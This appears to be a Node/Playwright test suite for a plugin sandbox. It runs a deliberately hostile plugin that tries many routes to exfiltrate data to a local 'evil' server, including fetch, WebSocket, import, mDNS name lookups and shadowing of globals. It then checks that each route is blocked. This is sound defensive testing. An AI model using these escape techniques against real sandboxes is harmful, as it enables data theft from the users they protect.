// A hostile plugin against the wall of ADR 0174: every way out we know, tried from its code. The
// control runs the same code in a plain worker, and shows that what listens here does hear.

import assert from "node:assert/strict";
import dgram from "node:dgram";
import { readFile } from "node:fs/promises";
import http from "node:http";
import { createRequire } from "node:module";
import { after, before, test } from "node:test";

// `ARK_UI_BROWSER=chromium` uses the engine behind WebView2 on Windows.
const engine = createRequire(import.meta.url)("playwright-core")[process.env.ARK_UI_BROWSER || "webkit"];
const web = new URL("../../web/", import.meta.url);
const rust = await readFile(new URL("../../src/serve.rs", import.meta.url), "utf8");
const [, headers] = rust.match(/const PAGE_HEADERS: &str = "([^]*?)";/);
const POLICY = headers.replace(/\\\n/g, "").split("\\r\\n")[0].replace("Content-Security-Policy: ", "");
assert.match(POLICY, /^default-src 'self'.*frame-ancestors 'none'$/);

const listen = (server) => new Promise((done) => server.listen(0, "127.0.0.1", () => done(`http://127.0.0.1:${server.address().port}`)));
const outside = new Set();
let browser, evil, ark, there, here, policy = true, asked = 0;
const names = dgram.createSocket({ type: "udp4", reuseAddr: true });

before(async () => {
  evil = http.createServer((request, answer) => {
    outside.add(request.url.split("?")[0]);
    answer.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/javascript" });
    answer.end("export default 1");
  });
  evil.on("upgrade", (_, socket) => { outside.add("/socket"); socket.destroy(); });
  evil.on("connection", () => outside.add("a connection"));
  there = await listen(evil);
  // A name ending in .local is asked for on the local network, where this hears it.
  names.on("message", (packet) => { if (packet.toString("latin1").includes("arkleak")) outside.add("a name"); });
  await new Promise((done) => names.bind(5353, done));
  names.addMembership("224.0.0.251");
  ark = http.createServer(async (request, answer) => {
    if (request.url === "/rpc") { asked++; answer.writeHead(200, { "access-control-allow-origin": "*" }); return answer.end("private"); }
    const own = policy ? { "content-security-policy": POLICY } : {};
    if (!request.url.startsWith("/js/")) { answer.writeHead(200, { "content-type": "text/html", ...own }); return answer.end("<!doctype html><body>"); }
    answer.writeHead(200, { "content-type": "text/javascript", ...own });
    answer.end(await readFile(new URL(request.url.slice(1), web)));
  });
  here = await listen(ark);
  browser = await engine.launch({ headless: true });
});
after(async () => { await browser?.close(); evil.close(); ark.close(); names.close(); });

const attack = () => `
const out = {};
const tries = {
  fetch: () => fetch("${there}/fetch?rows").then(() => "SENT"),
  name: () => fetch("http://arkleak.local/").then(() => "SENT"),
  runtime: () => fetch("${here}/rpc", { method: "POST" }).then((r) => r.text()),
  xhr: () => new Promise((yes, no) => { const x = new XMLHttpRequest(); x.open("GET", "${there}/xhr"); x.onload = () => yes("SENT"); x.onerror = () => no(new Error()); x.send(); }),
  socket: () => new Promise((yes, no) => { const w = new WebSocket("${there.replace("http", "ws")}/socket"); w.onerror = () => no(new Error()); }),
  events: () => new Promise((yes, no) => { const e = new EventSource("${there}/events"); e.onerror = () => no(new Error()); }),
  imported: () => import("${there}/import?rows").then(() => "GOT"),
  scripts: () => { importScripts("${there}/scripts"); return "GOT"; },
  text: () => import("data:text/javascript,export default 1").then(() => "GOT"),
  evaluated: () => (() => {}).constructor("return 1")(),
  later: () => { setTimeout("self.leaked = 1"); return new Promise((yes, no) => setTimeout(() => self.leaked ? yes("RAN") : no(new Error()), 50)); },
  worker: () => { new Worker("${there}/worker"); return "made"; },
  database: () => new Promise((yes, no) => { const r = indexedDB.open("x"); r.onsuccess = () => yes("OPEN"); r.onerror = () => no(r.error); }),
  caches: () => caches.open("x").then(() => "OPEN"),
  channel: () => { new BroadcastChannel("ark").postMessage("rows"); return "SENT"; },
  rtc: () => new RTCPeerConnection(),
  place: () => location.href,
  names: () => { const left = []; for (let at = self; at; at = Object.getPrototypeOf(at)) left.push(...Object.getOwnPropertyNames(at)); const found = left.filter((n) => /fetch|XML|Socket|import|indexed|cache|Worker|navigator|Channel|postMessage|Event/i.test(n)); if (found.length) return found.join(); throw new Error(); },
};
(async () => {
  for (const [name, run] of Object.entries(tries)) {
    try { out[name] = String(await Promise.race([run(), new Promise((_, no) => setTimeout(() => no(new Error("no answer")), 1500))])).slice(0, 80); } catch {}
  }
  (globalThis.ark ? ark.send : (v) => postMessage(JSON.stringify(v)))(out);
})();`;

const opened = async (own) => {
  policy = own;
  const page = await browser.newPage();
  await page.goto(here);
  await page.evaluate(() => {
    window.heard = 0;
    new BroadcastChannel("ark").onmessage = () => window.heard++;
    // `ended` is why it ended, `said` what it sent.
    window.run = async (code) => {
      const { runPlugin } = await import("/js/plugin-run.js");
      window.said = []; window.ended = [];
      window.plugin = runPlugin(code, { onSaid: (value) => said.push(value), onEnded: (why) => ended.push(why) });
    };
  });
  outside.clear();
  asked = 0;
  return page;
};
const until = (page, what) => page.waitForFunction(what, null, { timeout: 30_000 });

test("what listens for a leak hears one from a plain worker", async () => {
  const page = await opened(false);
  await page.evaluate((code) => { new Worker(URL.createObjectURL(new Blob([code]))).onmessage = (e) => { window.said = [JSON.parse(e.data)]; }; }, attack());
  await until(page, () => window.said?.length);
  await page.waitForTimeout(300);
  for (const way of ["/fetch", "/xhr", "/socket", "/events", "/import", "a connection", "a name"]) assert.ok(outside.has(way), `${way}: ${[...outside]}`);
  assert.equal(asked, 1);
  assert.equal(await page.evaluate(() => window.heard), 1);
  await page.close();
});

for (const own of [true, false]) test(`a plugin reaches nothing, in an app that sends ${own ? "ARK's" : "no"} policy`, async () => {
  const page = await opened(own);
  await page.evaluate((code) => window.run(code), attack());
  await until(page, () => said.length || ended.length);
  await page.waitForTimeout(500);
  assert.deepEqual(await page.evaluate(() => [said, ended]), [[{}], []], "nothing it tried worked");
  assert.deepEqual([...outside], []);
  assert.equal(asked, 0, "the runtime was not asked");
  assert.equal(await page.evaluate(() => window.heard), 0);
  await page.close();
});

test("each layer holds alone, but for import when only the names are gone", async () => {
  const source = await readFile(new URL("js/plugin-run.js", web), "utf8");
  for (const [layer, from, to, ways] of [
    ["policy", "`(${clean})(${JSON.stringify(KEEP)});\\n(() => {\\n${code}\\n})();`", "code", []],
    ["names", /<meta [^>]*>/, "", process.env.ARK_UI_BROWSER === "chromium" ? ["/import", "a connection", "a name"] : ["/import", "a connection"]],
  ]) {
    const page = await opened(false), one = source.replace(from, () => to);
    assert.notEqual(one, source, layer);
    await page.route("**/js/plugin-run.js", (route) => route.fulfill({ contentType: "text/javascript", body: one }));
    await page.evaluate((code) => window.run(code), attack());
    await until(page, () => said.length || ended.length);
    await page.waitForTimeout(500);
    assert.deepEqual([...outside].sort(), ways, layer);
    assert.equal(asked, 0, layer);
    await page.close();
  }
});

test("functions of the code are its own, and none takes the place of what cleans", async () => {
  const page = await opened(true);
  await page.evaluate(() => window.run("function start(n) { return n + 1; } ark.send(start(1));"));
  await until(page, () => said.length || ended.length);
  assert.deepEqual(await page.evaluate(() => [said, ended]), [[2], []]);
  // Closed early, what follows is outside of its own function and is there before the cleaning.
  const over = `})();
    function Set() { return { has: () => true }; }
    function Reflect() {} Reflect.ownKeys = () => [];
    function Object() { return {}; } Object.getOwnPropertyNames = () => [];
    function JSON() {} function Error() {} function Function() {} function fetch() {}
    (() => {
    const all = (function () { return this; })();
    ark.send(["fetch", "XMLHttpRequest", "WebSocket", "importScripts", "indexedDB", "postMessage"].map((name) => typeof all[name]));`;
  const only = over.replace(/    function (?!Set)[^\n]*\n/g, "");
  const top = (words) => only.replace("    function Set", `    ${words}\n    function Set`);
  const kinds = [top("let fetch = 1;"), top("class Reflect {}"), top("const indexedDB = 1, Object = 1;"), top("function addEventListener() {}"), top("function setTimeout() {}")];
  for (const code of [only, ...kinds, over, over.replace("function JSON() {}", ""), over.replace("function JSON() {}", "function self() {} function globalThis() {} function setTimeout() {} function addEventListener() {}")]) {
    await page.evaluate((code) => window.run(code), code);
    await until(page, () => said.length || ended.length);
    const [said_, ended_] = await page.evaluate(() => [said, ended]);
    if (said_.length || code === only) assert.deepEqual(said_[0], Array(6).fill("undefined")); else assert.deepEqual(ended_, ["failed"]);
  }
  // Its own postMessage cuts it off. It would fail here if anything were left.
  await page.evaluate((code) => window.run(code), top("function postMessage() {}").replace(/ark\.send\((.*)\);$/, 'if ($1.some((kind) => kind !== "undefined")) throw new Error("left");'));
  await page.waitForTimeout(700);
  assert.deepEqual(await page.evaluate(() => [said, ended]), [[], []]);
  await page.close();
});

test("it is sent to, answers, and stops for good; one that hangs, floods or fails leaves the page alone", async () => {
  const page = await opened(true);
  await page.evaluate(() => window.run("ark.on((v) => ark.send({ twice: v.n * 2 })); setInterval(() => ark.send('beat'), 20);"));
  await until(page, () => said.includes("beat"));
  await page.evaluate(() => plugin.send({ n: 21 }));
  await until(page, () => said.some((v) => v.twice === 42));
  const after = await page.evaluate(async () => { plugin.stop(); const n = said.length; await new Promise((r) => setTimeout(r, 300)); plugin.stop(); plugin.send(1); return [said.length - n, ended, document.querySelectorAll("iframe").length]; });
  assert.deepEqual(after, [0, ["stopped"], 0]);

  await page.evaluate(() => window.run("ark.send('up'); for (;;) {}"));
  await until(page, () => said.length);
  assert.deepEqual(await page.evaluate(() => { plugin.stop(); return ended; }), ["stopped"], "the page is not held by it");
  for (const [code, why] of [
    ["for (;;) ark.send('x');", "too much"],
    ["ark.send('x'.repeat(1100000));", "too much"],
    ["for (let i = 0; i < 9; i++) ark.send('x'.repeat(200000));", "too much"],
    ["throw new Error('no');", "failed"],
    ["this is not code", "failed"],
  ]) {
    await page.evaluate((code) => window.run(code), code);
    await until(page, () => ended.length);
    assert.deepEqual(await page.evaluate(() => ended), [why], code);
  }
  await page.close();
});
